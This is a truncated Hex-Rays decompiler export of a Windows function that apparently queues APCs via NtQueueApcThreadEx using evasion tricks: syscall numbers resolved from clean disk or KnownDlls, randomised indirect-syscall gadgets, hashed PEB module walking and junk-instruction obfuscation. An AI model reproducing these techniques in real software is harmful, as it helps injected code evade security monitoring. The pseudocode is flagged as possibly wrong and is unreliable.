// C / Hex-Rays export / saved IDB / unverified pseudocode.
// positive sp value has been detected, the output may be wrong!
__int64 __fastcall Exens_APC_NtQueueApcThreadEx(__int64 a1, __int64 a2, __int64 a3, __int64 a4)
{
  char v5; // si
  unsigned int v6; // edi
  int v7; // r14d
  unsigned int v8; // ebx
  unsigned int v10; // r9d
  int v11; // edi
  _DWORD *v12; // rax
  __int64 UInt32; // rcx
  int v15; // edi
  __int64 v16; // rsi
  int v17; // esi
  int v18; // ebx
  _DWORD *v19; // rax
  __int16 v20; // dx
  int v24; // ecx
  unsigned __int64 v25; // rdx
  unsigned int v29; // r8d
  __int64 v31; // r9
  unsigned int *v32; // r14
  unsigned __int64 v33; // rbx
  __int64 (__fastcall **v34)(__int64, __int64, __int64, __int64, _QWORD, _QWORD); // rax
  unsigned __int64 v35; // rcx
  __int64 (__fastcall *v36)(__int64, __int64, __int64, __int64, _QWORD, _QWORD); // rbx
  int v37; // eax
  __int64 v38; // rdi
  PPEB_LDR_DATA Ldr; // rdi
  __int64 p_InMemoryOrderModuleList; // rsi
  struct _LIST_ENTRY *Flink; // r14
  __int128 *v42; // rbx
  __int64 p_InLoadOrderModuleList; // rdi
  __int128 *v44; // r8
  __int64 v45; // r15
  unsigned int v46; // r13d
  char v47; // zf
  unsigned int v48; // esi
  unsigned __int64 v50; // rbx
  char v52; // r13
  unsigned __int64 v53; // rax
  __int64 v54; // rcx
  __int64 v55; // rdx
  __int64 v56; // r8
  unsigned __int64 v57; // rax
  __int64 v58; // rcx
  __int64 v59; // rdx
  __int64 v60; // r8
  __int64 v61; // r12
  __int128 *v62; // rcx
  __int64 v63; // rcx
  __int64 v64; // rcx
  unsigned int v65; // r13d
  __int64 v67; // rsi
  __int128 *v68; // r12
  __int128 *v69; // rdi
  __int128 *v70; // rdi
  __int64 v72; // rax
  __int128 *v73; // rdx
  __int64 v74; // r9
  unsigned int v77; // r8d
  __int64 v80; // r11
  int v81; // r10d
  unsigned __int64 v85; // rax
  __int64 v89; // rdx
  __int64 v90; // r8
  unsigned __int64 v91; // rax
  __int64 v92; // rcx
  __int64 v93; // rdx
  __int64 v94; // r8
  __int64 v95; // rcx
  __int64 v96; // r8
  __int64 v97; // rcx
  __int64 v98; // rdi
  __int64 v99; // rax
  bool v100; // cl
  __int64 v101; // rax
  __int64 v102; // rcx
  __int64 v103; // rcx
  unsigned __int64 v107; // rax
  __int64 v108; // rcx
  __int128 *v109; // r15
  __int64 v110; // rdi
  __int64 v111; // r12
  unsigned int v113; // r9d
  __int64 v114; // r10
  unsigned int v116; // r9d
  __int64 v117; // rdi
  int v118; // r11d
  char v120; // r11
  __int64 v121; // rcx
  __int64 v123; // rcx
  __int64 v124; // rax
  __int128 v125; // xmm1
  __int128 v126; // xmm2
  __int64 v127; // rsi
  __int64 v128; // rax
  __int64 v129; // rax
  int v130; // ecx
  __int64 v131; // rcx
  __int64 v132; // r13
  __int64 v133; // r15
  __int64 v134; // rax
  __int128 v135; // xmm0
  __int128 v136; // xmm1
  char v137; // r15
  __int64 *v138; // rbx
  __int64 *v139; // rdi
  __int64 v140; // rax
  _QWORD *v143; // r14
  _QWORD *v144; // r13
  int v145; // esi
  __int64 v146; // rax
  __int128 v150; // xmm0
  __int64 v153; // rax
  int v154; // r8d
  __int64 v155; // r9
  unsigned int v156; // ecx
  unsigned __int64 v157; // rdx
  __int64 v159; // r9
  __int64 v161; // rdx
  __int64 v165; // rax
  __int64 v166; // rax
  void (__fastcall ***v167)(void *, __int64); // rsi
  __int64 v168; // rax
  __int64 *v169; // rdi
  __int64 v170; // rbx
  __int64 v171; // r14
  __int64 *v172; // rsi
  __int64 v173; // rax
  char v174; // cl
  _QWORD *v176; // rsi
  _BYTE v177[40]; // [rsp-28h] [rbp-8C0h] BYREF
  __int64 v178; // [rsp+18h] [rbp-880h]
  _BYTE v179[104]; // [rsp+20h] [rbp-878h] BYREF
  void (__fastcall ***v180)(void *, __int64); // [rsp+88h] [rbp-810h] BYREF
  __int128 v181; // [rsp+90h] [rbp-808h]
  __int128 v182; // [rsp+A0h] [rbp-7F8h]
  __int128 v183; // [rsp+B0h] [rbp-7E8h]
  __int128 v184; // [rsp+C0h] [rbp-7D8h]
  __int128 v185; // [rsp+D0h] [rbp-7C8h]
  __int128 v186; // [rsp+E0h] [rbp-7B8h]
  unsigned __int16 v187; // [rsp+F0h] [rbp-7A8h]
  int v188; // [rsp+F2h] [rbp-7A6h]
  __int16 v189; // [rsp+F6h] [rbp-7A2h]
  __int64 v190; // [rsp+F8h] [rbp-7A0h]
  __int128 v191; // [rsp+100h] [rbp-798h]
  __int128 v192; // [rsp+110h] [rbp-788h]
  __int128 v193; // [rsp+120h] [rbp-778h]
  unsigned __int8 v194; // [rsp+130h] [rbp-768h]
  _DWORD v195[3]; // [rsp+131h] [rbp-767h]
  __int64 v196; // [rsp+140h] [rbp-758h]
  char v197; // [rsp+1E0h] [rbp-6B8h]
  int v198; // [rsp+1E8h] [rbp-6B0h]
  __int128 v199; // [rsp+1F0h] [rbp-6A8h]
  __int128 v200; // [rsp+200h] [rbp-698h]
  __int128 v201; // [rsp+210h] [rbp-688h]
  __int128 v202; // [rsp+220h] [rbp-678h]
  __int128 v203; // [rsp+230h] [rbp-668h]
  __int128 v204; // [rsp+240h] [rbp-658h]
  __int128 v205; // [rsp+250h] [rbp-648h]
  __int128 v206; // [rsp+260h] [rbp-638h] BYREF
  __int128 v207; // [rsp+270h] [rbp-628h]
  __int128 v208; // [rsp+280h] [rbp-618h]
  _OWORD v209[3]; // [rsp+300h] [rbp-598h] BYREF
  __int128 v210; // [rsp+330h] [rbp-568h]
  char v211; // [rsp+3A8h] [rbp-4F0h]
  __int64 v212; // [rsp+3B8h] [rbp-4E0h]
  _BYTE v213[160]; // [rsp+3C0h] [rbp-4D8h] BYREF
  int v214; // [rsp+460h] [rbp-438h] BYREF
  void (__fastcall ***v215)(void *, __int64); // [rsp+468h] [rbp-430h]
  __int128 v216; // [rsp+470h] [rbp-428h] BYREF
  __int128 v217; // [rsp+480h] [rbp-418h]
  char v218; // [rsp+490h] [rbp-408h]
  __int128 v219; // [rsp+510h] [rbp-388h] BYREF
  __int128 v220; // [rsp+520h] [rbp-378h]
  char v221; // [rsp+530h] [rbp-368h]
  void *v222; // [rsp+540h] [rbp-358h] BYREF
  __int128 v223; // [rsp+548h] [rbp-350h] BYREF
  __int128 v224; // [rsp+558h] [rbp-340h]
  __int128 v225; // [rsp+568h] [rbp-330h]
  __int128 v226; // [rsp+578h] [rbp-320h]
  __int128 v227; // [rsp+588h] [rbp-310h]
  __int128 v228; // [rsp+598h] [rbp-300h]
  __int16 v229; // [rsp+5A8h] [rbp-2F0h]
  int v230; // [rsp+5AAh] [rbp-2EEh]
  __int16 v231; // [rsp+5AEh] [rbp-2EAh]
  __int64 v232; // [rsp+5B0h] [rbp-2E8h]
  __int128 v233; // [rsp+5B8h] [rbp-2E0h]
  __int128 v234; // [rsp+5C8h] [rbp-2D0h]
  __int128 v235; // [rsp+5D8h] [rbp-2C0h]
  char v236; // [rsp+5E8h] [rbp-2B0h]
  char v237[7]; // [rsp+5E9h] [rbp-2AFh]
  char v238; // [rsp+5F0h] [rbp-2A8h]
  __int128 v239; // [rsp+5F8h] [rbp-2A0h] BYREF
  __int128 v240; // [rsp+608h] [rbp-290h]
  char v241; // [rsp+618h] [rbp-280h]
  __int128 v242; // [rsp+620h] [rbp-278h] BYREF
  __int128 v243; // [rsp+630h] [rbp-268h]
  __int64 v244; // [rsp+648h] [rbp-250h]
  __int64 v245; // [rsp+650h] [rbp-248h]
  __int64 v246; // [rsp+658h] [rbp-240h]
  __int64 v247; // [rsp+660h] [rbp-238h]
  __int128 v248; // [rsp+668h] [rbp-230h]
  __int128 v249; // [rsp+678h] [rbp-220h]
  __int64 v250; // [rsp+688h] [rbp-210h]
  __int128 v251; // [rsp+690h] [rbp-208h] BYREF
  __int128 v252; // [rsp+6A0h] [rbp-1F8h]
  __int128 v253; // [rsp+6B0h] [rbp-1E8h] BYREF
  __int64 v254; // [rsp+6C0h] [rbp-1D8h]
  unsigned __int64 v255; // [rsp+6C8h] [rbp-1D0h]
  __int64 v256; // [rsp+6D8h] [rbp-1C0h] BYREF
  __int64 v257; // [rsp+6E0h] [rbp-1B8h]
  __int64 v258; // [rsp+6E8h] [rbp-1B0h]
  unsigned __int64 v259; // [rsp+6F0h] [rbp-1A8h]
  char v260; // [rsp+6F8h] [rbp-1A0h]
  __int64 v261; // [rsp+700h] [rbp-198h] BYREF
  __int64 v262; // [rsp+708h] [rbp-190h]
  __int64 v263; // [rsp+710h] [rbp-188h]
  unsigned __int64 v264; // [rsp+718h] [rbp-180h]
  char v265; // [rsp+720h] [rbp-178h]
  __int64 v266; // [rsp+728h] [rbp-170h]
  __int64 v267; // [rsp+730h] [rbp-168h]
  __int64 v268; // [rsp+738h] [rbp-160h]
  __int128 v269; // [rsp+740h] [rbp-158h] BYREF
  __int128 v270; // [rsp+750h] [rbp-148h]
  char v271; // [rsp+760h] [rbp-138h]
  __int64 v272; // [rsp+768h] [rbp-130h]
  __int64 v273; // [rsp+770h] [rbp-128h]
  __int64 v274; // [rsp+778h] [rbp-120h]
  __int64 v275; // [rsp+780h] [rbp-118h]
  _DWORD v276[2]; // [rsp+788h] [rbp-110h]
  _DWORD v277[2]; // [rsp+790h] [rbp-108h]
  int v278; // [rsp+798h] [rbp-100h]
  __int16 v279; // [rsp+79Ch] [rbp-FCh]
  __int64 v280; // [rsp+7A0h] [rbp-F8h]
  int v281; // [rsp+7ACh] [rbp-ECh]
  __int16 v282; // [rsp+7B0h] [rbp-E8h]
  __int16 v283; // [rsp+7B2h] [rbp-E6h]
  char v284; // [rsp+7B5h] [rbp-E3h]
  unsigned __int8 v285; // [rsp+7B6h] [rbp-E2h]
  char v286; // [rsp+7B7h] [rbp-E1h]
  __int64 v287; // [rsp+7B8h] [rbp-E0h]

  v287 = -2i64;
  v245 = a3;
  v266 = a2;
  v244 = a1;
  v5 = BYTE4(g_SSN_NtQueueApcThreadEx);
  if ( BYTE4(g_SSN_NtQueueApcThreadEx) == 1 )
  {
    v6 = g_SSN_NtQueueApcThreadEx;
    v7 = 923885407 * *(_DWORD *)off_7FF61FA4CE88(0xB402A47FB5597F05ui64, 0xD7AF0F1AA0C0C277ui64, v209);
    v8 = 406432603 * *(_DWORD *)off_7FF61FA4CE60(0xAC4841F9F660398i64, 0x29510F1E7BDF42D5i64, v209) - v7 + 78003253;
    v10 = v8 % 0xA + 3;
    HIBYTE(_DX) = -((unsigned __int16)(_DX - v8) >> 8);
    __asm { rcr     dh, 2Bh }
    if ( v8 % 0xA >= 7 )
      v10 = v8 % 0xA - 7;
    v11 = (*((__int64 (__fastcall **)(_QWORD, _QWORD))&unk_7FF61FA4CAD8 + v10 + 101))(v6, v8);
    v12 = (_DWORD *)off_7FF61FA4CE60(0x88F887FF97608398ui64, 0xDBF30F0E82AE02CDui64, v209);
    _CL ^= 0x8Cu;
    __asm { rcr     cl, 0A7h }
    UInt32 = (((v8 ^ v11) - v7 - 909980648) ^ (332378790 - v7)) - v7;
    v15 = UInt32 + 406730301 * *v12 + 78003253;
    if ( (_DWORD)UInt32 + 406730301 * *v12 == -78003253 )
      goto LABEL_5;
LABEL_8:
    if ( !v5 )
    {
      v17 = 923885407 * *(_DWORD *)off_7FF61FA4CE88(0xB402A47FB5597F05ui64, 0xD7AF0F1AA0C0C277ui64, v209);
      v18 = *(_DWORD *)off_7FF61FA4CE60(0x88F887FF97608398ui64, 0xDBF30F0E82AE02CDui64, v209);
      v19 = (_DWORD *)off_7FF61FA4CE60(0xAC4841F9F660398i64, 0x29510F1E7BDF42D5i64, v209);
      _DX = -v20;
      _ECX = v15 + v17 - 78003253 - 406730301 * v18;
      __asm { rcr     dl, cl }
      _EDX = _ECX ^ (332378790 - v17);
      v24 = v17 + _EDX;
      __asm { rcr     dx, 1Ah }
      v25 = (unsigned int)(406432603 * *v19 - (v17 - 78003253));
      _BitScanReverse64(&_R8, v25);
      _RCX = (unsigned int)v25 ^ (v24 + 909980648);
      LOWORD(_R8) = -(__int16)_R8;
      __asm { rcr     r8b, cl }
      _R9 = (unsigned __int16)v179 << 11;
      __asm { rcl     r9b, 7 }
      v29 = (406432603 * *v19 - (v17 - 78003253)) % 0xAu;
      __asm { rcl     r9w, cl }
      v31 = 101i64;
      if ( v29 != 9 )
        v31 = v29 + 102;
      UInt32 = (unsigned int)((__int64 (__fastcall **)(__int64, __int64, _OWORD *))qword_7FF61FA4C638)[v31](
                               _RCX,
                               v25,
                               v209) | 0x100000000i64;
      g_SSN_NtQueueApcThreadEx = UInt32;
    }
    v32 = (unsigned int *)g_MT19937_StatePtr;
    if ( g_MT19937_StatePtr )
    {
      v33 = (unsigned __int64)(g_SyscallGadgetPool_VecEnd - g_SyscallGadgetPool_VecBegin) >> 3;
      if ( (_DWORD)v33 )
      {
        v35 = (unsigned int)v33
            * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
        if ( (int)v33 - 1 >= (unsigned int)v35 && -(int)v33 % (unsigned int)v33 > (unsigned int)v35 )
        {
          do
            v35 = (unsigned int)v33 * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32(v32);
          while ( -(int)v33 % (unsigned int)v33 > (unsigned int)v35 );
        }
        UInt32 = HIDWORD(v35);
      }
      else
      {
        UInt32 = (unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
      }
      v34 = (__int64 (__fastcall **)(__int64, __int64, __int64, __int64, _QWORD, _QWORD))(g_SyscallGadgetPool_VecBegin
                                                                                        + 8i64 * (int)UInt32);
    }
    else
    {
      v34 = (__int64 (__fastcall **)(__int64, __int64, __int64, __int64, _QWORD, _QWORD))g_SyscallGadgetPool_VecBegin;
    }
    v36 = *v34;
    __rdtsc();
    v37 = v36(UInt32, 1i64, v245, a4, 0i64, 0i64);
    v38 = v266;
    goto LABEL_176;
  }
  v15 = Exens_ResolveSSN_FromCleanDiskOrKnownDlls(793603210, 1937095351);
  if ( v15 )
    goto LABEL_8;
LABEL_5:
  if ( qword_7FF61FA5BAD0 )
  {
    v16 = qword_7FF61FA5BAD0 ^ 0x57B13D1AE8C91977i64;
    goto LABEL_175;
  }
  v274 = a4;
  Ldr = NtCurrentPeb()->Ldr;
  p_InMemoryOrderModuleList = (__int64)&Ldr->InMemoryOrderModuleList;
  Flink = Ldr->InMemoryOrderModuleList.Flink;
  v42 = &v206;
  sub_7FF61F871010(&v206, &Flink[-1], 152i64);
  p_InLoadOrderModuleList = (__int64)&Ldr->InLoadOrderModuleList;
  sub_7FF61F871010(&v216, p_InLoadOrderModuleList, 152i64);
  *((_QWORD *)&v209[0] + 1) = Flink;
  sub_7FF61F871010(&v209[1], &v206, 152i64);
  v211 = 1;
  v212 = p_InMemoryOrderModuleList;
  sub_7FF61F871010(v213, &v216, 152i64);
  v213[152] = 1;
  v214 = 0;
  sub_7FF62022BB2F(0i64, &v214, 0i64);
  sub_7FF61F871010(&v180, v209, 352i64);
  v198 = v214;
  BYTE1(v42) = ((unsigned __int16)&v206 >> 8) | 0xBE;
  v215 = v180;
  v267 = *((_QWORD *)&v181 + 1);
  v45 = v181;
  LOWORD(v42) = (unsigned __int16)Flink | 0xB293 | (unsigned __int16)v42;
  v273 = *((_QWORD *)&v182 + 1);
  v268 = v182;
  v209[0] = v183;
  v46 = a4 - DWORD2(v182);
  v209[1] = v184;
  LOWORD(v46) = -(__int16)v46;
  v209[2] = v185;
  v210 = v186;
  v48 = v187;
  LOBYTE(v46) = !v47;
  v281 = v188;
  LOWORD(v46) = v46 ^ 0x630A;
  _RCX = (unsigned int)(__PAIR64__(v46, (unsigned int)v42) >> 21);
  v282 = v189;
  __asm { rcl     rcx, 87h }
  v275 = v190;
  v208 = v193;
  v207 = v192;
  v206 = v191;
  v50 = v194;
  *(_DWORD *)((char *)v276 + 3) = *(_DWORD *)((char *)v195 + 3);
  v276[0] = v195[0];
  _R12 = v196;
  v52 = v197;
  v280 = v196;
  v286 = v197;
LABEL_23:
  v284 = v52 & (v45 != _R12);
  v246 = (unsigned __int16)v48;
  v272 = (unsigned __int16)v48 >> 1;
  v250 = (unsigned __int16)v48 & 0xFFFE;
  while ( 1 )
  {
    if ( (v50 & 1) != 0 )
    {
      if ( v45 == _R12 )
        goto LABEL_135;
      v241 = 0;
      v218 = 0;
      if ( (unsigned __int16)v48 >= 2u )
      {
        v269 = 0i64;
        *(_QWORD *)&v270 = 0i64;
        *((_QWORD *)&v270 + 1) = 7i64;
        if ( (unsigned __int16)v48 <= 0xFu )
        {
          v285 = v50;
          v61 = v272;
          *(_QWORD *)&v270 = v272;
          sub_7FF61F8716B0(&v269, 0i64);
          *((_WORD *)&v269 + v61) = 0;
          LODWORD(v50) = v285;
        }
        else
        {
          sub_7FF61F220190((unsigned int)&v269, v272, (_DWORD)v44, v272, 0);
        }
        v62 = &v269;
        if ( *((_QWORD *)&v270 + 1) >= 8ui64 )
          v62 = (__int128 *)v269;
        sub_7FF61F871010(v62, v275, v246);
        v55 = *((_QWORD *)&v269 + 1);
        v56 = v269;
        v53 = *((_QWORD *)&v270 + 1);
        v54 = v270;
      }
      else
      {
        v53 = 7i64;
        v54 = 0i64;
        v55 = 0i64;
        v56 = 0i64;
      }
      v261 = v56;
      v262 = v55;
      v263 = v54;
      v264 = v53;
      v265 = 1;
      sub_7FF61F24DE70(&v216, &v261);
      if ( v265 == 1 && v264 >= 8 )
      {
        v63 = v261;
        if ( 2 * v264 + 2 >= 0x1000 )
        {
          if ( (unsigned __int64)(v261 - 8 - *(_QWORD *)(v261 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v63 = *(_QWORD *)(v261 - 8);
        }
        sub_7FF61F55F4AC(v63);
      }
      v59 = *((_QWORD *)&v216 + 1);
      v60 = v216;
      v57 = *((_QWORD *)&v217 + 1);
      v58 = v217;
    }
    else
    {
      if ( !v284 )
      {
LABEL_135:
        LOBYTE(p_InLoadOrderModuleList) = 1;
        goto LABEL_137;
      }
      v241 = 0;
      v57 = 7i64;
      v58 = 0i64;
      v59 = 0i64;
      v60 = 0i64;
    }
    v256 = v60;
    v257 = v59;
    v258 = v58;
    v259 = v57;
    v260 = 1;
    sub_7FF61F24DE70(&v239, &v256);
    if ( v260 == 1 && v259 >= 8 )
    {
      v64 = v256;
      if ( 2 * v259 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v256 - 8 - *(_QWORD *)(v256 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v64 = *(_QWORD *)(v256 - 8);
      }
      sub_7FF61F55F4AC(v64);
    }
    v65 = v50;
    _RBX = v48;
    v67 = v45;
    v252 = v240;
    v251 = v239;
    v68 = &v251;
    if ( *((_QWORD *)&v240 + 1) >= 8ui64 )
      v68 = (__int128 *)v251;
    v69 = &v253;
    if ( (_QWORD)v240 )
    {
      v45 = (__int64)v68 + 2 * v240;
      v70 = v68;
      do
      {
        *(_WORD *)v70 = sub_7FF61F842EE4(*(unsigned __int16 *)v68);
        v68 = (__int128 *)((char *)v68 + 2);
        v70 = (__int128 *)((char *)v70 + 2);
      }
      while ( v68 != (__int128 *)v45 );
      _CL = v252;
      v69 = &v253;
      if ( (_QWORD)v252 )
      {
        v72 = *((_QWORD *)&v252 + 1);
        v73 = &v251;
        if ( *((_QWORD *)&v252 + 1) >= 8ui64 )
          v73 = (__int128 *)v251;
        LODWORD(v44) = -1;
        v74 = 0i64;
        do
        {
          _R10D = *((unsigned __int16 *)v73 + v74);
          _R11 = (unsigned __int8)(_R10D ^ (unsigned __int8)v44);
          v77 = dword_7FF61F98AAC8[_R11] ^ ((unsigned int)v44 >> 8);
          LODWORD(_R11) = (unsigned __int8)~(_BYTE)_R11 | (1 << (char)v179);
          v77 ^= 0xFEA1C0DE;
          __asm { rcr     r11b, cl }
          _R10D >>= 8;
          _R11 = _byteswap_ulong(_R11);
          __asm { rcl     r11, cl }
          v80 = _R10D ^ (unsigned __int8)v77;
          __asm { rcr     r10b, 27h }
          v81 = dword_7FF61F98AAC8[v80] ^ (v77 >> 8);
          LODWORD(v44) = v81 ^ 0xFEA1C0DE;
          ++v74;
        }
        while ( (_QWORD)v252 != v74 );
        if ( v81 == 656884054 )
        {
          _R12D = (_DWORD)v68 - (__CFSHR__(v252, v252) + (_DWORD)v67);
          v202 = v210;
          v201 = v209[2];
          v200 = v209[1];
          v199 = v209[0];
          LOWORD(_R12D) = _R12D | (1 << ((unsigned __int8)dword_7FF61F98AAC8 & 0xF));
          v278 = v281;
          v279 = v282;
          v203 = v206;
          v204 = v207;
          v205 = v208;
          __asm { rcr     r12d, 0B4h }
          *(_DWORD *)((char *)v277 + 3) = *(_DWORD *)((char *)v276 + 3);
          v277[0] = v276[0];
          p_InLoadOrderModuleList = 1i64;
          LOWORD(_R12D) = _byteswap_ushort(_R12D);
          *(_QWORD *)&v248 = v67;
          __asm { rcr     r12w, 8Fh }
          *((_QWORD *)&v248 + 1) = v267;
          *(_QWORD *)&v249 = v268;
          __asm { rcl     ch, cl }
          *((_QWORD *)&v249 + 1) = v273;
          v283 = _RBX;
          v247 = v275;
          _R12 = v280;
          v45 = v67;
          v48 = _RBX;
          __asm { rcl     rbx, cl }
          v50 = v65;
          v52 = v286;
          if ( *((_QWORD *)&v252 + 1) < 8ui64 )
            goto LABEL_130;
          goto LABEL_126;
        }
      }
    }
    v271 = 0;
    v241 = 0;
    if ( (v65 & 1) == 0 )
    {
      v91 = 7i64;
      v92 = 0i64;
      v93 = 0i64;
      v94 = 0i64;
      _R12 = v280;
      goto LABEL_77;
    }
    v218 = 0;
    if ( (unsigned __int16)_RBX < 2u )
    {
      v85 = 7i64;
      _RCX = 0i64;
      _R12 = (unsigned __int8)dword_7FF61F98AAC8;
      __asm { rcr     r12b, cl }
      v89 = 0i64;
      v90 = 0i64;
      _R12 = v280;
      goto LABEL_70;
    }
    v253 = 0i64;
    v254 = 0i64;
    v255 = 7i64;
    if ( (unsigned __int16)_RBX <= 0xFu )
    {
      v45 = v272;
      v254 = v272;
      sub_7FF61F8716B0(&v253, 0i64);
      *((_WORD *)&v253 + v45) = 0;
      _R12 = v280;
      if ( v255 < 8 )
        goto LABEL_69;
LABEL_68:
      v69 = (__int128 *)v253;
      goto LABEL_69;
    }
    sub_7FF61F220190((unsigned int)&v253, v272, (_DWORD)v44, v272, 0);
    _R12 = v280;
    if ( v255 >= 8 )
      goto LABEL_68;
LABEL_69:
    sub_7FF61F871010(v69, v275, v246);
    v89 = *((_QWORD *)&v253 + 1);
    v90 = v253;
    _RCX = v254;
    v85 = v255;
LABEL_70:
    v261 = v90;
    v262 = v89;
    v263 = _RCX;
    v264 = v85;
    v265 = 1;
    sub_7FF61F24DE70(&v216, &v261);
    if ( v265 == 1 && v264 >= 8 )
    {
      v95 = v261;
      if ( 2 * v264 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v261 - 8 - *(_QWORD *)(v261 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v95 = *(_QWORD *)(v261 - 8);
      }
      sub_7FF61F55F4AC(v95);
    }
    v93 = *((_QWORD *)&v216 + 1);
    v94 = v216;
    v91 = *((_QWORD *)&v217 + 1);
    v92 = v217;
LABEL_77:
    v256 = v94;
    v257 = v93;
    v258 = v92;
    v259 = v91;
    v260 = 1;
    sub_7FF61F24DE70(&v239, &v256);
    if ( v260 == 1 && v259 >= 8 )
    {
      v97 = v256;
      if ( 2 * v259 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v256 - 8 - *(_QWORD *)(v256 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v97 = *(_QWORD *)(v256 - 8);
      }
      sub_7FF61F55F4AC(v97);
    }
    v217 = v240;
    v216 = v239;
    if ( !(_QWORD)v240 )
      goto LABEL_87;
    v45 = (__int64)&v216;
    if ( *((_QWORD *)&v217 + 1) >= 8ui64 )
      v45 = v216;
    v98 = v45 + 2 * v240;
    LOWORD(v96) = 46;
    v99 = sub_7FF61F579240(v45, v98, v96);
    v100 = v99 != v98;
    v101 = v99 - v45;
    if ( v101 != -2 && v100 )
    {
      sub_7FF61F24E070(&v242, &v216, 0i64, v101 >> 1);
      if ( *((_QWORD *)&v217 + 1) >= 8ui64 )
      {
        v121 = v216;
        _DL = v120;
        __asm { rcl     dl, 1 }
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v217 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v216 - 8 - *(_QWORD *)(v216 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v121 = *(_QWORD *)(v216 - 8);
        }
        sub_7FF61F55F4AC(v121);
      }
    }
    else
    {
LABEL_87:
      v243 = v217;
      v242 = v216;
    }
    v219 = v242;
    v220 = v243;
    *(_QWORD *)&v243 = 0i64;
    *((_QWORD *)&v243 + 1) = 7i64;
    LOWORD(v242) = 0;
    v221 = 1;
    sub_7FF61F24DE70(&v269, &v219);
    if ( v221 == 1 )
    {
      if ( *((_QWORD *)&v220 + 1) >= 8ui64 )
      {
        v102 = v219;
        if ( (unsigned __int64)(2i64 * *((_QWORD *)&v220 + 1) + 2) >= 0x1000 )
        {
          if ( (unsigned __int64)(v219 - 8 - *(_QWORD *)(v219 - 8)) >= 0x20 )
            sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
          v102 = *(_QWORD *)(v219 - 8);
        }
        sub_7FF61F55F4AC(v102);
      }
      *(_QWORD *)&v220 = 0i64;
      *((_QWORD *)&v220 + 1) = 7i64;
      LOWORD(v219) = 0;
    }
    if ( *((_QWORD *)&v243 + 1) >= 8ui64 )
    {
      v103 = v242;
      if ( (unsigned __int64)(2i64 * *((_QWORD *)&v243 + 1) + 2) >= 0x1000 )
      {
        if ( (unsigned __int64)(v242 - 8 - *(_QWORD *)(v242 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v103 = *(_QWORD *)(v242 - 8);
      }
      sub_7FF61F55F4AC(v103);
    }
    LOBYTE(v45) = v45 | 0x2E;
    v217 = v270;
    v216 = v269;
    _R15 = v45 & 0xFFFD;
    _CL = _R12;
    __asm { rcl     r15w, cl }
    v107 = *((_QWORD *)&v270 + 1);
    v108 = v269;
    v109 = &v216;
    if ( *((_QWORD *)&v270 + 1) >= 8ui64 )
      v109 = (__int128 *)v216;
    if ( !(_QWORD)v270 )
      goto LABEL_113;
    v110 = 2 * v270;
    v111 = 0i64;
    do
    {
      *(_WORD *)((char *)v109 + v111) = sub_7FF61F842EE4(*(unsigned __int16 *)((char *)v109 + v111));
      v111 += 2i64;
    }
    while ( v110 != v111 );
    v108 = v216;
    _DL = v217;
    v107 = *((_QWORD *)&v217 + 1);
    _R12 = v280;
    if ( (_QWORD)v217 )
    {
      v44 = &v216;
      if ( *((_QWORD *)&v217 + 1) >= 8ui64 )
        v44 = (__int128 *)v216;
      v113 = -1;
      v114 = 0i64;
      v45 = v67;
      v48 = _RBX;
      v50 = v65;
      do
      {
        _R11D = *((unsigned __int16 *)v44 + v114);
        v116 = dword_7FF61F98AAC8[(unsigned __int8)(_R11D ^ v113)] ^ (v113 >> 8) ^ 0xFEA1C0DE;
        _R11D >>= 8;
        v117 = _R11D ^ (unsigned __int8)v116;
        __asm { rcl     r11b, 3 }
        v118 = dword_7FF61F98AAC8[v117] ^ (v116 >> 8);
        v113 = v118 ^ 0xFEA1C0DE;
        ++v114;
      }
      while ( (_QWORD)v217 != v114 );
      v52 = v286;
      if ( v118 == 656884054 )
      {
        __asm { rcr     dl, 80h }
        v202 = v210;
        v201 = v209[2];
        v200 = v209[1];
        v199 = v209[0];
        v278 = v281;
        v279 = v282;
        v203 = v206;
        v204 = v207;
        v205 = v208;
        LODWORD(v44) = *(_DWORD *)((char *)v276 + 3);
        *(_DWORD *)((char *)v277 + 3) = *(_DWORD *)((char *)v276 + 3);
        v277[0] = v276[0];
        p_InLoadOrderModuleList = 1i64;
        v247 = v275;
        v283 = v48;
        *((_QWORD *)&v249 + 1) = v273;
        *(_QWORD *)&v249 = v268;
        *((_QWORD *)&v248 + 1) = v267;
        *(_QWORD *)&v248 = v45;
        if ( *((_QWORD *)&v217 + 1) <= 7ui64 )
          goto LABEL_125;
      }
      else
      {
        p_InLoadOrderModuleList = 0i64;
        if ( *((_QWORD *)&v217 + 1) < 8ui64 )
          goto LABEL_125;
      }
    }
    else
    {
LABEL_113:
      p_InLoadOrderModuleList = 0i64;
      v45 = v67;
      v48 = _RBX;
      v50 = v65;
      v52 = v286;
      if ( v107 <= 7 )
        goto LABEL_125;
    }
    if ( 2 * v107 + 2 >= 0x1000 )
    {
      if ( (unsigned __int64)(v108 - 8 - *(_QWORD *)(v108 - 8)) >= 0x20 )
        sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
      v108 = *(_QWORD *)(v108 - 8);
    }
    sub_7FF61F55F4AC(v108);
LABEL_125:
    v72 = *((_QWORD *)&v252 + 1);
    if ( *((_QWORD *)&v252 + 1) < 8ui64 )
      goto LABEL_130;
LABEL_126:
    v123 = v251;
    if ( (unsigned __int64)(2 * v72 + 2) >= 0x1000 )
    {
      if ( (unsigned __int64)(v251 - 8 - *(_QWORD *)(v251 - 8)) >= 0x20 )
